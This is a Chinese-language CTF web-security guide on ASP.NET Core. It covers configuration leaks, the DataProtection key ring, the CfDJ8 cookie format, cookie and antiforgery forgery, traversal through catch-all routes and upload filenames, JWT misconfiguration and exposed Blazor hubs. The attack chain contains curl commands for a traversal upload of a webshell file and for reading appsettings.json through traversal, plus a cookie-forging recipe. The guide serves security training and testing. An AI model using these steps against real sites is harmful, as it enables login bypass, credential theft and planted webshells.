---
title: CTF Web - ASP.NET Core 密钥环与配置泄露
categories: ["web"]
topics:
  - appsettings 配置泄露
  - DataProtection 密钥环
  - Cookie 与 Antiforgery 伪造
  - minimal API 路由穿越
  - IFormFile 文件名穿越
  - JWT 与 Blazor 端点
signals:
  - appsettings.json
  - ASP.NET Core
  - CfDJ8
  - DataProtection-Keys
  - _blazor/negotiate
  - EnableUnsafeBinaryFormatterSerialization
load_when: 目标是 ASP.NET Core（Kestrel/IIS）站点，出现 appsettings.json、`CfDJ8` 开头的 Cookie、`/_blazor/negotiate` 或 DataProtection 密钥目录时。
---

# CTF Web - ASP.NET Core 密钥环与配置泄露

> **适用版本**: ASP.NET Core 3.1–9.x，Kestrel / IIS 反代，MVC / minimal API / Razor Pages / Blazor Server
> **最后更新**: 2026-12-06
> **覆盖**: 配置泄露、密钥环与 `CfDJ8` 载荷、Cookie/Antiforgery 伪造、异常页、路由穿越、上传文件名、Razor、JWT、BinaryFormatter、Blazor hub
> **边界**: Web Forms 的 ViewState / `LosFormatter` / MachineKey 见 `knowledge/web-dotnet.md`，本文只做 Core 侧延伸
> **参考**: Microsoft Learn 官方文档 9 条，见文末

---

## 识别与 Triage

先分清 Core 与老 Framework：Core 没有 `__VIEWSTATE`/`__EVENTVALIDATION`，鉴权靠 Cookie 票据或 JWT，密钥在 **DataProtection key ring** 而非 `machineKey`。

1. 响应头：`Server: Kestrel`、`X-Powered-By: ASP.NET`、`Set-Cookie: .AspNetCore.Cookies=`、`.AspNetCore.Antiforgery.*=`、`.AspNetCore.Session=`。
2. 文件：`/appsettings.json`、`/appsettings.Development.json`、`/web.config`、`/Properties/launchSettings.json`、`/bin/`、`/obj/`。
3. 错误页：`UseDeveloperExceptionPage` 开启时 500 带栈、请求头、Cookie；关闭时只有 "An error occurred while processing your request."。
4. Blazor：首页引 `_framework/blazor.server.js` 或 `blazor.web.js` → 试 `POST /_blazor/negotiate?negotiateVersion=1`。

| 现象 | 推断 | 下一步 |
|------|------|--------|
| `Set-Cookie: .AspNetCore.Cookies=CfDJ8...` | Cookie 认证 + DataProtection | 取密钥环伪造 |
| `/appsettings.json` 200 | webroot 配成了项目根 | 抠 `ConnectionStrings` |
| 500 页含 `Microsoft.AspNetCore.` 栈 | `UseDeveloperExceptionPage` 开着 | 读环境变量与路径 |
| `/_blazor/negotiate` 200 | Blazor Server hub 公开 | 拿 `connectionToken` |

---

## 核心知识点

### 配置与文件泄露

- `ConnectionStrings:Default` 常是 SQL Server 连接串（`Server=db;User Id=sa;Password=...`），拿到即横向数据库。
- `appsettings.Development.json` 覆盖 `Logging:LogLevel`、`DetailedErrors`，并暴露本地路径；`launchSettings.json` 给 `applicationUrl`、`ASPNETCORE_ENVIRONMENT`、`ASPNETCORE_URLS`。
- `web.config` 是 IIS 侧证据：`<aspNetCore processPath="dotnet" arguments=".\App.dll">`、`ANCM` 环境变量、`<requestFiltering>`；根因多是 `UseStaticFiles` 的 `WebRootPath` 被改成 `.` 或发布了源码/`.git`。

### DataProtection 密钥环

- 用途：Cookie、`Antiforgery` token、`TempData` 的对称加密 + 完整性；算法 AES-256-CBC + HMACSHA256，单 key 默认 90 天滚动。
- 默认位置：Windows `%LOCALAPPDATA%\ASP.NET\DataProtection-Keys`，Linux/macOS `$HOME/.aspnet/DataProtection-Keys`，容器常挂 `/keys`（`PersistKeysToFileSystem(new DirectoryInfo("/keys"))`）。
- 文件格式：`key-{guid}.xml`，根 `<key id="..." version="1">`，含 `creationDate`/`activationDate`/`expirationDate`、`<descriptor deserializerType="...">` 内的 `<encryption algorithm="AES_256_CBC" />` 与 `<validation algorithm="HMACSHA256" />`；可选 `<enc:encryptedSecret decryptorType="..."><encryptedKey><value>…</value></encryptedKey></enc:encryptedSecret>`。撤销用 `revocation-{timestamp}.xml` / `revocation-{guid}.xml`，`<key id="*" />` 表示撤销该时间点前全部 key。
- 保护方式：`ProtectKeysWithDpapi()`（Windows DPAPI，同机同用户可直接解）、`ProtectKeysWithDpapiNG()`、`ProtectKeysWithCertificate(thumbprint)`（需私钥）、Azure Key Vault。**没有 `<encryptedSecret>` 说明密钥明文，直接可用**。
- 应用隔离：`DataProtection:ApplicationDiscriminator`（或 `SetApplicationName`）作为 purpose 第一段；共享密钥环时该值必须一致才能解开别人的载荷。

### 载荷格式（CfDJ8）

```text
[0:4]   魔数 09 F0 C9 F0  -> base64 前缀恒为 "CfDJ8"
[4:20]  key id（16 字节 GUID，小端 bytes_le）
[20:]   IV + AES-256-CBC 密文 + HMACSHA256
```

所以 `CfDJ8` 只说明"这是 DataProtection 保护的"，**key id 在魔数之后**；把它与 `key-{guid}.xml` 对照即可确认目标用的是哪把 key、手上的密钥环是否同一份。Antiforgery 隐藏域 `__RequestVerificationToken` 同理。

### Cookie / Antiforgery 伪造

- Cookie 认证 purpose 链：`"Microsoft.AspNetCore.Authentication.Cookies.CookieAuthenticationMiddleware"` + 方案名（默认 `Cookies`）+ `"v2"`，外层再套 discriminator（需实测）。
- Antiforgery purpose 约 `"Microsoft.AspNetCore.Antiforgery.AntiforgeryToken.v1"`（需按目标版本验证）。
- 伪造三件套：密钥环可读 + 密钥可用（无 `encryptedSecret` 或能解 DPAPI）+ purpose 正确。缺的通常是 discriminator。
- 票据结构（`AuthenticationTicket`）序列化版本敏感，优先用官方 `DataProtectionProvider` 生成，或先登录拿真票据再改字段。

### 开发者异常页

- 只有 `IsDevelopment()` 才挂 `UseDeveloperExceptionPage`；判定看 500 页内容与 `ASPNETCORE_ENVIRONMENT`。
- 泄露：异常消息（含 SQL 原文）、完整栈（绝对路径）、请求头与 Cookie、路由值、`Query` —— 路径用来定位上传目录与密钥目录。

### minimal API 与静态文件

- `app.MapGet("/{**path}", ...)`、`MapGet("/files/{*path}")` 是 catch-all，`path` 可能含 `..`、`%2e%2e`、`..%2f`；Kestrel 会规范化，但 Nginx `proxy_pass` 不解码、IIS 双重解码时常能穿透到 handler。
- 判定点是 **handler 有没有校验**：`Path.Combine(root, path)` 后是否 `Path.GetFullPath()` 并比较前缀；没有就是穿越。
- `UseStaticFiles()`（`StaticFileMiddleware`）默认只服务 webroot 并拒绝 `..`，**本身不穿越**；但不过滤点文件（`.env`、`.git`），`WebRootPath` 配错即源码泄露。`UseDirectoryBrowser()`/`UseFileServer()` 残留会直接列目录。

### 上传：IFormFile.FileName

- `IFormFile.FileName` 是客户端原值，框架不清洗；`Path.GetFileName()` 才清洗。`Path.Combine(dir, file.FileName)` 即穿越 + 任意后缀写入。
- `ContentDispositionHeaderValue` 解析 `filename="..."`（需引号）与 `filename*=UTF-8''...`（RFC 5987，优先）；未加引号时 `;` 截断，造成代理/WAF 与框架对文件名的理解不一致。`file.ContentType` 也是客户端声明，拿它做校验等于没校验。

### Razor Pages 表达式边界

- `@Model.X` 自动 HTML 编码，`@Html.Raw(Model.X)` 不编码（主要 XSS 点）；`@@` 输出字面 `@`，`@{ ... }` 是代码块，`@(表达式)` 显式括起。
- 编码只管 HTML 上下文：`<a href="@Model.Url">` 里 `javascript:` 照样执行；`<script>var x="@Model.X"</script>` 可被 `</script>` 闭合。Tag Helper `asp-for` 生成的 `name` 决定绑定字段，与 mass assignment 同源。

### JWT Bearer 校验缺失

- 典型错配：`ValidateIssuer = false`、`ValidateAudience = false`、`ValidateLifetime = false`、`ValidateIssuerSigningKey = false`。
- 后果：自签 token 可用；`alg:none` 一般被库拒绝，但 `kid` 指向可预测 JWKS 文件、或 `Authority` 指向可控地址（SSRF + JWKS 投毒）时可伪造。还要看 `RequireHttpsMetadata=false`、`ValidAlgorithms` 未限制。
- 易踩坑：`MapInboundClaims` 默认 true，`role` 被映射成长 URI，授权按 `ClaimTypes.Role` 判断时会"认证过、授权不过"。

### BinaryFormatter 与 .NET 5+

- .NET 5+ 默认禁用：`Deserialize` 抛 `PlatformNotSupportedException`（"BinaryFormatter serialization and deserialization are disabled"）。
- 打开方式：`.csproj` 的 `<EnableUnsafeBinaryFormatterSerialization>true</EnableUnsafeBinaryFormatterSerialization>`，或 runtimeconfig 的 `System.Runtime.Serialization.EnableUnsafeBinaryFormatterSerialization=true`。开关没开时转 `Newtonsoft.Json` 的 `TypeNameHandling`（见 `knowledge/web-dotnet.md`）。

### Blazor Server hub

- `POST /_blazor/negotiate?negotiateVersion=1` 返回 `connectionId`、`connectionToken`、`availableTransports`；再 `GET /_blazor?id=<connectionToken>` 升级 WebSocket，**circuit id** 在 hub 消息里。
- 协商无需认证说明 hub 公开：可发 `DispatchBrowserEvent`、`RenderRootComponent` 越权渲染组件、触发服务端方法。需要构造 SignalR 帧（`\x1e` 分隔 JSON，`type:1` invocation + `target` + `arguments`），组件名可从 `_framework` 资源与页面里挖。帧格式与 `negotiateVersion` 版本敏感，需按目标版本验证。

---

## 攻击链与解题流程

### Step 1: 判定 Core / Framework 与托管方式

**目的**: 决定走密钥环还是 ViewState/MachineKey。

**命令**:

```bash
curl -si 'http://T/' | grep -iE 'server:|x-powered-by|set-cookie'
curl -s -o /dev/null -w 'appsettings:%{http_code}\n' 'http://T/appsettings.json'
curl -s 'http://T/' | grep -oiE '__VIEWSTATE|blazor\.server\.js|_framework/blazor'
```

**失败分支**:
- 有 `__VIEWSTATE` → 老 Framework，回 `knowledge/web-dotnet.md`。
- 只见 `Server: nginx` → 反代，穿越与编码要在 nginx 侧再试。
- 全 404 → webroot 在子目录，试 `/wwwroot/appsettings.json`。

### Step 2: 抓配置与连接串

**目的**: 拿 `ConnectionStrings`、认证配置、密钥目录线索。

**命令**:

```bash
curl -s 'http://T/appsettings.json' | grep -o '"ConnectionStrings".*'
curl -s 'http://T/appsettings.Development.json'
curl -s 'http://T/Properties/launchSettings.json' | head -c 400
```

**失败分支**:
- JSON 带注释解析失败 → 用 `grep -o` 直接抠，别交给 `json.load`。
- 403 → 转 Step 3，从异常页读路径再穿越。

### Step 3: 触发异常页拿栈与路径

**目的**: 确认 Development 并拿到绝对路径、SQL、Cookie。

**命令**:

```bash
curl -s "http://T/api/values?id=1'" | grep -oE '(Microsoft|System)\.[A-Za-z.]+Exception[^<]*' | head
curl -s "http://T/api/values?id=1'" | grep -oE '[A-Z]:\\\\[^<"]+' | head
```

**失败分支**:
- 只回 "An error occurred..." → Production，转 Step 2 找文件。
- 500 但无栈 → 是自定义 `UseExceptionHandler`，改打 `/Logs/*.log`。

### Step 4: 解析 Cookie 载荷与 key id

**目的**: 确认是 DataProtection 载荷并定位密钥环。

**命令**:

```bash
C=$(curl -si 'http://T/' | grep -i '\.AspNetCore\.Cookies=' | sed -E 's/.*Cookies=([^;]+).*/\1/')
python dp_parse.py "$C"
```

**失败分支**:
- `binascii.Error` → 先 `urllib.parse.unquote`，再补 `=` 填充。
- `payload too short` → 不是 DataProtection 载荷（可能是 Session 或自定义加密）。
- key id 与手上 `key-*.xml` 都对不上 → 密钥环换了或不是这份，去找 `/keys`、备份、镜像层。

### Step 5: 用密钥环伪造 Cookie

**目的**: 直接生成合法票据，绕过登录。

**命令**:

```bash
mkdir -p /tmp/keys && cp key-*.xml /tmp/keys/
dotnet run --project forge.csproj -- /tmp/keys "Cookies" "v2" ticket.bin
```

**失败分支**:
- 解出乱码/校验失败 → purpose 或 discriminator 不对，把应用名作为第一段再试。
- `CryptographicException: key ... is not available` → 密钥被 DPAPI/证书保护，放弃伪造转 Step 6。
- 版本不符（3.1 与 8/9 的票据序列化不同）→ 用目标同版本包。

### Step 6: 上传/穿越/Blazor 落地

**目的**: 没有密钥时用写入或 hub 越权拿数据。

**命令**:

```bash
curl -s -F 'file=@shell.txt;filename=../../wwwroot/x.aspx' 'http://T/api/upload'
curl -s 'http://T/files/..%2f..%2fappsettings.json'
curl -s -X POST 'http://T/_blazor/negotiate?negotiateVersion=1' | head -c 200
```

**失败分支**:
- 上传 200 但找不到文件 → 看返回的保存路径，试 `/wwwroot/`、`/uploads/`。
- 穿越 400 → Kestrel 拦 `..`，改双编码或走 nginx 不解码路径。
- negotiate 401 → hub 有认证，回 Step 5。

---

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
|------|----------|------|
| appsettings 直读 | webroot 配成项目根 | `ConnectionStrings`、`DetailedErrors` |
| launchSettings 泄露 | 发布带 `Properties/` | `applicationUrl`、`ASPNETCORE_ENVIRONMENT` |
| web.config 泄露 | IIS 部署未屏蔽 | `processPath`/`arguments`/`ANCM` |
| 密钥环可读 | `/keys` 挂载或穿越 | `key-*.xml` 明文即用 |
| Cookie 伪造 | 密钥环 + purpose 正确 | `CfDJ8` 后 16 字节对齐 key id |
| Antiforgery 重放 | 同密钥环 | `__RequestVerificationToken` 可伪造 |
| 异常页栈泄露 | Development + 未包装 | 路径、SQL、Cookie 全给 |
| catch-all 穿越 | `{**path}` 未校验前缀 | `..%2f`、双编码、反代不解码 |
| 上传名穿越 | `Path.Combine(dir, FileName)` | `filename=../../wwwroot/x.aspx` |
| JWT 校验关闭 | `Validate*=false` | 自签 HS256 或 `kid` 指向可控 JWKS |
| Blazor hub 公开 | negotiate 无认证 | 拿 `connectionToken` 发 invocation |

---

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
|------|------|------|
| Python | 3.10+ | 解析载荷与 key id |
| .NET SDK | 8.0/9.0 | `DataProtectionProvider` 伪造 |
| `Microsoft.AspNetCore.DataProtection` | 与目标同大版本 | 载荷兼容 |
| curl | 8.x | 手工验证与上传 |

### 载荷解析脚本

```python
#!/usr/bin/env python3
# dp_parse.py —— 解析 ASP.NET Core DataProtection 载荷 / Antiforgery token
import base64, sys, uuid, urllib.parse

def parse(value: str) -> dict:
    value = urllib.parse.unquote(value.strip().strip('"'))
    raw = base64.urlsafe_b64decode(value + '=' * (-len(value) % 4))
    if len(raw) < 20:
        raise ValueError(f'payload too short: {len(raw)}')
    is_dp = raw[:4] == bytes.fromhex('09f0c9f0')
    return {
        'is_dataprotection': is_dp,
        'b64_prefix': base64.b64encode(raw[:4]).decode(),
        'key_id': str(uuid.UUID(bytes_le=raw[4:20])) if is_dp else None,
        'total_len': len(raw),
    }

if __name__ == '__main__':
    for v in sys.argv[1:]:
        print(parse(v))
```

### 伪造要点

`DataProtectionProvider.Create(new DirectoryInfo(keysDir))` → `CreateProtector(appName, "Microsoft.AspNetCore.Authentication.Cookies.CookieAuthenticationMiddleware", "Cookies", "v2")` → `Protect(plaintext)`，输出 base64url 去填充即新 Cookie。`appName` 取 `DataProtection:ApplicationDiscriminator`，必须与目标一致。

---

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|--------|------|----------|
| 把 `CfDJ8` 当 key id | 前 4 字节永远对不上 | 魔数是 `09F0C9F0`，key id 从第 5 字节起 |
| 忘 discriminator | 解密异常或校验失败 | 把应用名作为 purpose 第一段再试 |
| 以为有密钥环就能伪造 | `CryptographicException` | 看 XML 里有无 `encryptedSecret` |
| 拿 Core 套路打 Framework | 没有 `.AspNetCore.*` | 先看有无 `__VIEWSTATE` |
| 认为 `UseStaticFiles` 会穿越 | 一直 404 | 静态中间件拒 `..`，穿越在自定义 handler |
| 上传只改 `Content-Type` | 校验过但仍是 `.png` | 要改 `filename=` 不是 `type=` |
| Razor 编码当安全 | `javascript:` 仍执行 | Razor 只做 HTML 编码，不校验 scheme |
| BinaryFormatter 报错就放弃 | `PlatformNotSupportedException` | 查 `EnableUnsafeBinaryFormatterSerialization` |
| negotiate 200 就当能执行 | 连上无响应 | 需正确帧格式与组件名 |

---

## 进阶方向

1. **密钥环来源面**：目录穿越读 `/keys`、SSRF 打内部端口、`keys.zip`/`.bak` 备份、容器镜像层。
2. **Antiforgery → CSRF 链**：伪造 token 后跨站构造表单，配合 `SameSite=None` 完成带外操作。
3. **Blazor 深挖**：`DispatchBrowserEvent` 参数注入、`RenderRootComponent` 渲染管理组件、`JSInterop` 泄漏 host 函数。
4. **上传落地组合**：文件名穿越 + 覆盖 `web.config` 触发 ANCM 重新加载，或写 `.asax`/`.config`。
5. **minimal API 绑定**：`[FromQuery]`/`[FromBody]` 混用使白名单校验与真实取值不同源。

---

## 参考来源

- Key storage format in ASP.NET Core（密钥环 XML 与撤销文件）: https://learn.microsoft.com/en-us/aspnet/core/security/data-protection/implementation/key-storage-format （访问于 2026-12-06）
- Data Protection configuration（`PersistKeysToFileSystem`/`ProtectKeysWith*`/`SetApplicationName`）: https://learn.microsoft.com/en-us/aspnet/core/security/data-protection/configuration/overview （访问于 2026-12-06）
- Replacing `<machineKey>` in ASP.NET（密钥体系差异）: https://learn.microsoft.com/en-us/aspnet/core/security/data-protection/compatibility/replacing-machinekey （访问于 2026-12-06）
- Configure JWT bearer authentication（`TokenValidationParameters`）: https://learn.microsoft.com/en-us/aspnet/core/security/authentication/configure-jwt-bearer-authentication （访问于 2026-12-06）
- BinaryFormatter security guide（.NET 5+ 禁用与开关）: https://learn.microsoft.com/en-us/dotnet/standard/serialization/binaryformatter-security-guide （访问于 2026-12-06）
- Static files in ASP.NET Core（`UseStaticFiles`/`UseDirectoryBrowser`）: https://learn.microsoft.com/en-us/aspnet/core/fundamentals/static-files （访问于 2026-12-06）
- Route handlers in Minimal API apps（`{**path}`）: https://learn.microsoft.com/en-us/aspnet/core/fundamentals/minimal-apis/route-handlers （访问于 2026-12-06）
- ASP.NET Core Blazor SignalR guidance（`/_blazor` 与 circuit）: https://learn.microsoft.com/en-us/aspnet/core/blazor/fundamentals/signalr （访问于 2026-12-06）
- Upload files in ASP.NET Core（`IFormFile` 与 `Content-Disposition`）: https://learn.microsoft.com/en-us/aspnet/core/mvc/models/file-uploads （访问于 2026-12-06）
